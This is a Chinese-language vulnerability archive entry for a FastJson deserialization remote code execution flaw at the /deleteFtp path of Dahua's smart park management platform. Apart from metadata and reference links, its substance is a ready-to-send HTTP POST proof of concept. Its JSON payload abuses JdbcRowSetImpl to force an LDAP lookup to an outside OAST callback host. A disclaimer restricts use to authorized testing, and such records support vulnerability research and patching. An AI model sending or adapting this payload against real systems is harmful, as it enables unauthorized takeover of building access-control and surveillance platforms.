---
title: 大华智慧园区综合管理平台 /deleteFtp 路径存在FastJson 远程代码执行
cve: ''
severity: 严重
type: 远程代码执行
vendor: 大华
product: 大华智慧园区综合管理平台
published: '2023-08-18'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/25d74af5-cae8-453b-8de5-d6e1b2d51a4c
biupoc_url: https://poc.biu.life/ti/U3PeGa6tH1Fcdd4jrE71NssGxbUXSxbHgrfsdaVExOpcqqNOEluUzYz7fyEHIhydakG14vhvYlFUZ0gLd_I59zSwH98iQK1F023D260F7FuK4ksUrC808ludPWsijxuBPJJ6lr_2quHiHBsnfJPB3-g-
references:
- https://zhuanlan.zhihu.com/p/670389435
- https://github.com/zan8in/pocwiki/blob/main/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0_deleteFtp_%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/wan___she__pi/article/details/138247446
- https://blog.nsfocus.net/dahua/
- https://x.threatbook.com/v5/article?threatInfoID=46450
- https://gitea.com/Run0nceEx/POC
- https://github.com/eeeeeeeeee-code/POC
- https://blog.csdn.net/gavinxiong/article/details/149119169
- https://cn-sec.com/archives/3125666.html
- https://zhuanlan.zhihu.com/p/4249525215
- https://gitea.com/anfugui/11111
- https://www.gitlink.org.cn/dnrops/wy876_POC
- https://www.gitlink.org.cn/dnrops/2024-POC
---

# 大华智慧园区综合管理平台 /deleteFtp 路径存在FastJson 远程代码执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/U3PeGa6tH1Fcdd4jrE71NssGxbUXSxbHgrfsdaVExOpcqqNOEluUzYz7fyEHIhydakG14vhvYlFUZ0gLd_I59zSwH98iQK1F023D260F7FuK4ksUrC808ludPWsijxuBPJJ6lr_2quHiHBsnfJPB3-g-) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程代码执行
- **影响产品**：大华智慧园区综合管理平台
- **收录日期**：2023-08-18
- **PoC 状态**：Public

## 描述

大华智慧园区综合管理平台 deleteFtp 远程代码执行漏洞

## PoC

```http
POST /CardSolution/card/accessControl/swingCardRecord/deleteFtp HTTP/1.1
Host: 
Content-Type: application/json

{"ftpUrl":{"e":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},"f":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://clmmm09r8kkedikc4900otiwibdhw1i7t.oast.fun","autoCommit":true}}}
```

独立文件：[`pocs/2023/2023_大华智慧园区综合管理平台-deleteftp-路径存在fastjson-远程代码执行.http`](../../pocs/2023/2023_大华智慧园区综合管理平台-deleteftp-路径存在fastjson-远程代码执行.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/25d74af5-cae8-453b-8de5-d6e1b2d51a4c
- https://zhuanlan.zhihu.com/p/670389435
- https://github.com/zan8in/pocwiki/blob/main/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0_deleteFtp_%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/wan___she__pi/article/details/138247446
- https://blog.nsfocus.net/dahua/
- https://x.threatbook.com/v5/article?threatInfoID=46450
- https://gitea.com/Run0nceEx/POC
- https://github.com/eeeeeeeeee-code/POC
- https://blog.csdn.net/gavinxiong/article/details/149119169
- https://cn-sec.com/archives/3125666.html
- https://zhuanlan.zhihu.com/p/4249525215
- https://gitea.com/anfugui/11111
- https://www.gitlink.org.cn/dnrops/wy876_POC
- https://www.gitlink.org.cn/dnrops/2024-POC
